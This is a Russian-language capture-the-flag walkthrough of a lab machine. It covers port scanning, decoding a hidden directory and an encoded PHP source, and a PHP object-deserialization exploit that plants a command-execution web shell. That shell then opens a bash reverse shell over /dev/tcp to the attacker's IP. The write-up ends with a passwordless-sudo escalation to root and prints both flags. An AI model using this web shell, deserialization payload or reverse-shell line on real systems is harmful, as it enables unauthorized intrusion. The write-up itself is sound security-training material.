Сложность - средняя.

Найти:
user.txt, root.txt, Что такое скрытый каталог?(первые 128 символов ...)

Решение:

1.Сканируем порты машины:
```bash
  └─$ nmap -sS -sC -sV -p- -v 10.113.180.155 
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-15 14:25 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 14:25
  Completed NSE at 14:25, 0.00s elapsed
  Initiating NSE at 14:25
  Completed NSE at 14:25, 0.00s elapsed
  Initiating NSE at 14:25
  Completed NSE at 14:25, 0.00s elapsed
  Initiating Ping Scan at 14:25
  Scanning 10.113.180.155 [4 ports]
  Completed Ping Scan at 14:25, 0.06s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 14:25
  Completed Parallel DNS resolution of 1 host. at 14:25, 0.50s elapsed
  Initiating SYN Stealth Scan at 14:25
  Scanning 10.113.180.155 [65535 ports]
  sendto in send_ip_packet_sd: sendto(5, packet, 44, 0, 10.113.180.155, 16) => Operation not permitted
  Offending packet: TCP 192.168.135.177:48216 > 10.113.180.155:53 S ttl=42 id=41475 iplen=44  seq=2744620736 win=1024 <mss 1460>
  Discovered open port 80/tcp on 10.113.180.155
  Discovered open port 22/tcp on 10.113.180.155
  sendto in send_ip_packet_sd: sendto(5, packet, 44, 0, 10.113.180.155, 16) => Operation not permitted
  Offending packet: TCP 192.168.135.177:48218 > 10.113.180.155:53 S ttl=47 id=16999 iplen=44  seq=2744489666 win=1024 <mss 1460>
  sendto in send_ip_packet_sd: sendto(5, packet, 44, 0, 10.113.180.155, 16) => Operation not permitted
  Offending packet: TCP 192.168.135.177:48220 > 10.113.180.155:53 S ttl=43 id=17550 iplen=44  seq=2744358596 win=1024 <mss 1460>
  Stats: 0:00:15 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
  SYN Stealth Scan Timing: About 48.32% done; ETC: 14:26 (0:00:15 remaining)
  Stats: 0:00:16 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
  SYN Stealth Scan Timing: About 51.60% done; ETC: 14:26 (0:00:15 remaining)
  Stats: 0:00:18 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
  SYN Stealth Scan Timing: About 55.41% done; ETC: 14:26 (0:00:14 remaining)
  Stats: 0:00:20 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
  SYN Stealth Scan Timing: About 62.50% done; ETC: 14:26 (0:00:11 remaining)
  Completed SYN Stealth Scan at 14:26, 27.24s elapsed (65535 total ports)
  Initiating Service scan at 14:26
  Scanning 2 services on 10.113.180.155
  Completed Service scan at 14:26, 6.17s elapsed (2 services on 1 host)
  NSE: Script scanning 10.113.180.155.
  Initiating NSE at 14:26
  Completed NSE at 14:26, 1.68s elapsed
  Initiating NSE at 14:26
  Completed NSE at 14:26, 0.20s elapsed
  Initiating NSE at 14:26
  Completed NSE at 14:26, 0.00s elapsed
  Nmap scan report for 10.113.180.155
  Host is up (0.081s latency).
  Not shown: 65532 closed tcp ports (reset)
  PORT   STATE    SERVICE VERSION
  22/tcp open     ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   2048 e8:da:b7:0d:a7:a1:cc:8e:ac:4b:19:6d:25:2b:3e:77 (RSA)
  |   256 c1:0c:5a:db:6c:d6:a3:15:96:85:21:e9:48:65:28:42 (ECDSA)
  |_  256 0f:1a:6a:d1:bb:cb:a6:3e:bd:8f:99:8d:da:2f:30:86 (ED25519)
  53/tcp filtered domain
  80/tcp open     http    Apache httpd 2.4.18 ((Ubuntu))
  | http-robots.txt: 1 disallowed entry 
  |_/StuxCTF/
  |_http-server-header: Apache/2.4.18 (Ubuntu)
  | http-methods: 
  |_  Supported Methods: GET HEAD POST OPTIONS
  |_http-title: Default Page
  Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 14:26
  Completed NSE at 14:26, 0.00s elapsed
  Initiating NSE at 14:26
  Completed NSE at 14:26, 0.00s elapsed
  Initiating NSE at 14:26
  Completed NSE at 14:26, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 36.14 seconds
             Raw  packets sent: 65621 (2.887MB) | Rcvd: 65535 (2.621MB)
```

2.Заходим на http:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/1af02148-e09e-4395-b16e-16de3998e2d1" />
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/a576ce77-4e1d-4019-b494-ba779686cc2a" />
Посмотрев на страницу разработчика, вспоминаем, что у нас была подсказка в условии, как раз, видимо, по этим значениям.
```
Что такое скрытый каталог?

ПОДСКАЗКА: g ^ a mod p, g ^ b mod p, g ^ C mod p

первые 128 символов ...
```
Закидываем это в ИИ, чтобы не тратить время на математические преобразования, и получаем:
```
47315028937264895539131328176684350732577039984023005189203993885687328953804202704977050807800832928198526567069446044422855055
```
Переходим на http://10.113.180.155/47315028937264895539131328176684350732577039984023005189203993885687328953804202704977050807800832928198526567069446044422855055/:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/8a3bbf59-6f02-4499-bab2-189b3b90a07d" />
<!DOCTYPE html>
    <head>
        <title>StuxCTF</title>
	<meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1">
        <link rel="stylesheet" href="assets/css/bootstrap.min.css" />
        <link rel="stylesheet" href="assets/css/style.css" />
    </head>
        <body>
        <nav class="navbar navbar-default navbar-fixed-top">
          <div class="container">
            <div class="navbar-header">
              <button type="button" class="navbar-toggle collapsed" data-toggle="collapse" data-target="#navbar" aria-expanded="false" aria-controls="navbar">
                <span class="sr-only">Toggle navigation</span>
              </button>
              <a class="navbar-brand" href="index.php">Home</a>
            </div>
          </div>
        </nav>
        <!-- hint: /?file= -->
        <div class="container">
            <div class="jumbotron">
				<center>
					<h1>Follow the white rabbit..</h1>
				</center>
            </div>
        </div>            
        <script src="assets/js/jquery-1.11.3.min.js"></script>
        <script src="assets/js/bootstrap.min.js"></script>
    </body>
</html>
Здесь замечаем 2 пункта, которые далее, очень нам помогают -> "index.php" и <!-- hint: /?file= -->. Пробуем перейти на http://10.113.180.155/47315028937264895539131328176684350732577039984023005189203993885687328953804202704977050807800832928198526567069446044422855055/?file=index.php:
```
3d3d67432b384349794a47502b7757623068324c386f67507641696369786a50355232626939435067414349676f67507641696369786a5030425861794e326376776a50694d6e617534576174354363684a48647a523362764a324c7a70324c7a52585a7a4e585969307a59794e484930425861794e32633841434967414349674143494b347a4c67496e5938344464776c6d636a4e334c38346a497a706d4c756c5762754d6a4c78456a4c78305365795657647870324c7a70324c7a52585a7a4e585969307a59794e484930425861794e32633841434967414349674143494b347a4c67496e593841434967414349674143496741434967346a647052324c3841434967414349674143494b347a4c67496e5938346a647052324c38414349674143496741434967414349676f67507641696369786a507956476475563259767754434a6b51434b347a4c67496e593834544d6f39435075344364704a6d59684a48496c5258616f6448496c68476467633362737832624735544d6f7854434a6b51434a6f67507641696369786a507956476475563259386b51434a6b67432b384349794a47502b496962764a4864764a576231706d49394d336368783259675958616b784449674143496741434967414349674169432b384349794a47502b4969636c35576168526e62764e6d49394d336368783259675958616b7844496741434967414349676f67507641696369786a507430434939554762705a32507641694f303557616f42534c744543506741434967414349674169432b384349794a47502b595859753943506741434967414349674169432b384349794a47502b5958616b394350674143496741434967414349676f67507641696369786a50326c475a76774449674143496741434967414349674169432b384349794a47502b45324c3855576276686b5069414861773543656c526d62704a53506d566d636f4269496b355759794a574c79466d5932466d6269307a637a4647626a42535938414349674143496741434967414349674143494b347a4c67496e5938346a6276524864314a324c38414349674143496741434967414349674143494b347a4c67496e5938346a626842336376776a62766c47646864576132466d62675547626e64326255356a4935786d62763169637a4a53507a4e5859734e4749754647637a78444967414349674143496741434967414349674143494b347a4c67496e5938346a4979466d5932466d6269307a6373396d63303532626a315359704a58596749535a7a7857596d4a53506b56475a754647633456574c686c6d636842694979466d5932466d626a4953503056325a7946476474454764685247496955326377464762733932596930545a7364325a7652584c685258596b4269496b5632637746476273393259675547626e64326230316963684a6d6468356d49394d3363687832596749696276524864314a6d4939554763355248497539476430566e5938414349674143496741434967414349674143494b347a4c67496e5938346a497956475a6856476174495859695a5859754a53507a4e5859734e4749326c475a38414349674143496741434967414349676f67507641696369786a506949585a756c5759303532626a4a53507a4e5859734e4749326c475a384143496741434967414349674169432b384349794a47502b4943637652584c6b564765705a574c79466d5932466d626751486231466d5a6c52574c79466d5932466d6267495859695a5859754a53507a4e5859734e474932466d623841434967414349674143494b347a4c67496e59383454656b396d593841434967414349674143494b347a4c67496e593834445a6856476176774449674143494b347a4c67496e5938347a4c674979637a4e6d4c6c785765304e334c7a4e3359764d48646c4e3363684a53506d566d636f4269493056575a6f4e585a736c48647a4a535073566d6367736d62707847506741434967414349674169432b384349794a47502b384349694d33636a35696270316d4c77466d63304e486476396d59764d33636a397963305632637a466d493959575a796847496951585a6c6832636c785765304e6e493977575a79427961756c47623841434967414349674143494b347a4c67496e5938346a497830545a734632597a314362686c47647035576167774361305257613331535a6a6c6d646c5257506f52485a70646e4939516e626c526e62764e474969516e63764233646c6c6d646930545a74466d62674547646c3147506741434967414349674169432b384349794a47502b49434f74594556564a535030563263794647616a42535930565762386b67432b384349794a47502b554762306c476476776a52554e4565315233552b554762306c47643841434967414349674143494b347a4c67496e593834445a6856476138414349674169432b384349794a47502b7757623068474946425657554e3054454643504b347a4c67496e59386f67507641696369787a4f706b535a74466d6266564762705a474a6f4d486475564764753932596652585a6e39565a736c6d5a6f556d6570785759704a585a7a3557644b347a4c67496e5938306e432b384349794a4750376b534b706b534b3035575a303532626a52434973496949677779636e4647646b67535a6a46476277566d63664a48647a686963694a44627568535a6b393259755632583059545a7a466d596f59585a794a48647a6843656c686d4d756c6d59673847616a5647496741434967414349676f67507641696369787a4f704969496777694969675365684a6e6368425350674d335a6852484a6741434967414349674169432b384349794a4750376b535a74466d6266564762705a474a6f4d486475564764753932596652585a6e39565a736c6d5a673044493035575a303532626a5243496741434967414349676f67507641696369787a65704943636f426e4c3456475a756c6d493930545a74466d6266564762705a474a6f5957614b347a4c67496e59386f675076416963697854664b347a4c67496e5938736a49685133637068585267386d6267554762705a6b49673847616a5647496741434967414349676f67507641696369787a65706b535a74466d6266564762705a474a6f4d48647a6c47656c39565a736c6d5a6841694a6d41534b6c3157597539565a736c6d5a6b6743646c4e33637068695a707067507641696369787a4f6464535a736c6d5a6e734656466430586b41535067555762683532586c7857616d5269432b384349794a47504b347a4c67496e59386f675076416963697854664b347a4c67496e59383048496741434967414349676f67507641696369787a4f7045476468526d50744d58616f52484a6777535a736c6d5a2b307963706847646b6779633035575a303532626a394664314233586c7857616d42434967414349674143496741434967414349674169432b384349794a4750376c434b304e5764795233636c52325866426962766c47646a3557646d42434967414349674143494b347a4c67496e5938736a49304e585a304243637456485a69415350674547646852474a674d5761734a57647742434967414349674143494b347a4c67496e5938736a49306848647541586231526d49673044496c7857616d5243496a6c4762695648636741434967414349674169432b384349794a47503742535a736c6d5a674d3363687832594b347a4c67496e593873544b7767795a756c4764793947636c4a335879396d6379566d432b384349794a4750  
```

3.Cервер сделал:

PHP -> Base64 -> reverse -> hex

А нам нужно сделать обратно:

hex -> reverse -> Base64 decode

И после этого мы получим исходник:
```php
  error_reporting(0);
  
  class file {
      public $file = "dump.txt";
      public $data = "dump test";
  
      function __destruct(){
          file_put_contents($this->file, $this->data);
      }
  }
  
  $file_name = $_GET['file'];
  
  if(isset($file_name) && !file_exists($file_name)){
      echo "File no Exist!";
  }
  
  if($file_name=="index.php"){
      $content = file_get_contents($file_name);
      $tags = array("", "");
      echo bin2hex(strrev(base64_encode(
          nl2br(str_replace($tags, "", $content))
      )));
  }
  
  unserialize(file_get_contents($file_name));
```
Уязвимость находится здесь - ```php unserialize(file_get_contents($file_name));```

4.Создаём файл serialize.php:
```php
  <?php
  
  class file {
      public $file = "cmd.php";
      public $data = '<?php
  if(isset($_REQUEST["cmd"])){
      echo "<pre>";
      system($_REQUEST["cmd"]);
      echo "</pre>";
      die;
  }
  ?>';
  }
  
  echo serialize(new file);
```
Записываем в payload.txt:
```bash
  php serialize.php > payload.txt
```
Включаем, с помощью Python, веб-сервер:
```bash
  python3 -m http.server 8000 --bind 0.0.0.0
```
И перекачиваем его в систему машины:
```bash
  curl 'http://10.113.180.155/47315028937264895539131328176684350732577039984023005189203993885687328953804202704977050807800832928198526567069446044422855055/?file=http://192.168.135.177:8000/payload.txt'
```
Теперь подключаем слушатель портов на нашей атакующей машине:
```bash
  nc -lvnp 4444
```
И теперь, с помощью полученной cmd команды получаем reverse-shell:
```bash
  curl --get 'http://10.113.180.155/47315028937264895539131328176684350732577039984023005189203993885687328953804202704977050807800832928198526567069446044422855055/cmd.php' \
    --data-urlencode 'cmd=bash -c "bash -i >& /dev/tcp/192.168.135.177/4444 0>&1"'
```
На своей машине получаем:
```bash
  └─$ nc -lvnp 4444
  listening on [any] 4444 ...
  connect to [192.168.135.177] from (UNKNOWN) [10.113.180.155] 59740
  bash: cannot set terminal process group (732): Inappropriate ioctl for device
  bash: no job control in this shell
  <2704977050807800832928198526567069446044422855055$ ls
  ls
  assets
  cmd.php
  index.php
  shell.php
  <2704977050807800832928198526567069446044422855055$ ls -la
  ls -la
  total 24
  drwxrwxrwx 3 www-data www-data 4096 Sep 15 11:42 .
  drwxr-xrwx 3 www-data www-data 4096 Aug  8  2019 ..
  drwxrwxrwx 4 www-data www-data 4096 Nov  6  2016 assets
  -rw-r--r-- 1 www-data www-data  115 Sep 15 11:48 cmd.php
  -rwxrwxrwx 1 www-data www-data 1749 Aug  8  2019 index.php
  -rw-r--r-- 1 www-data www-data   56 Aug  8  2019 shell.php
```

5.Мы вошли в систему под обычным пользователем. По классике, заходим в /home и смотрим есть ли там наш user.txt
```bash
www-data@ubuntu:/$ cd ho
cd home/
www-data@ubuntu:/home$ ls
ls
grecia
www-data@ubuntu:/home$ cd gr
cd grecia/
www-data@ubuntu:/home/grecia$ ls
ls
user.txt
www-data@ubuntu:/home/grecia$ cat user
cat user.txt 
0b6044b7807dd100b9e30f1bd09db53f
```
1й флаг есть. Теперь посмотрим, что мы умеем делать под sudo без использования пароля:
```bash
  www-data@ubuntu:/home/grecia$ sudo -l
  sudo -l
  Matching Defaults entries for www-data on ubuntu:
      env_reset, mail_badpass,
      secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User www-data may run the following commands on ubuntu:
      (ALL) NOPASSWD: ALL
```
Этот вывод означает то, что нам доступна любая команда без использования пароля для sudo => сразу пробуем повысить привелегии:
```bash
  www-data@ubuntu:/home/grecia$ id
  id
  uid=33(www-data) gid=33(www-data) groups=33(www-data)
  www-data@ubuntu:/home/grecia$ sudo cd root
  sudo cd root
  sudo: cd: command not found
  www-data@ubuntu:/home/grecia$ sudo su
  sudo su
  sudo whoami
  root
  cd /root
  ls
  root.txt
  cat root.txt
  0028454003b42601548df551b738976c
```
Вот и наш root.txt)
